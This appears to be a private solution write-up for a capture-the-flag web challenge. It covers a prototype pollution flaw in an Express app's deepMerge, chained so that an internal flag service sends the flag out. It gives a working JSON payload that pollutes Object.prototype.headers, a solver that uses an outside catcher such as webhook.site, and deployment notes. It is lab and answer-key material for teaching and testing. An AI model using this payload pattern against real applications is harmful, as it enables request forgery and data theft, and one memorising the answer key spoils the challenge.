# Alerty: private solution

## Bug

`POST /alert` runs `deepMerge(alert, req.body)` with no guard on `__proto__`.
`express.json()` keeps a literal `"__proto__"` key as an own property, so the merge walks
`alert.__proto__` (AlertProto) and then `AlertProto.__proto__` (Object.prototype).

Polluting `Object.prototype.headers` affects the very next line:
`fetch(webhookUrl, { method: 'POST', body })`. node-fetch reads `init.headers`, finds the
inherited object, and sends our headers. The internal flag service on
`127.0.0.1:6767` POSTs `FLAG` to whatever URL is in the `x-remote` request header.

## Solve

```json
POST /alert
Content-Type: application/json

{"title":"t","message":"m","severity":"INFO",
 "webhookUrl":"http://127.0.0.1:6767/",
 "__proto__":{"__proto__":{"headers":{"x-remote":"https://<your catcher>"}}}}
```

The page shows the success banner. The catcher receives one `text/plain` POST whose body is the flag.

```sh
python3 solution/solve.py https://<instance-host>          # uses webhook.site, prints the flag
python3 solution/solve.py https://<instance-host> --catch https://your.listener/
```

Stdlib only. Exit 0 with the flag on the last line; exit 1 if nothing arrives within 30 s.

## Notes

- Needs instance egress (`egress: true`). Without it the flag service cannot reach the
  catcher and the solver times out.
- The form posts urlencoded, and `qs` drops `__proto__`. Players must switch to JSON.
- Pollution lasts for the life of the process. A second run against the same instance
  still works. Restart the instance to reset it.
- `start.sh` launches the Express app with `env -u FLAG`; only the loopback flag
  service has the flag.

## Smoke test (fresh deployment)

1. `GET /` returns 200 and shows the Alerty form.
2. A normal form submit to an unreachable webhook shows the red "Delivery failed" banner.
3. `solve.py` prints the deployed flag.

Local run, 2026-12-11: `python tools/challenge.py local web/alerty`, then
`python3 -I solution/solve.py http://127.0.0.1:8080` printed `Alphactf{local_test}`.
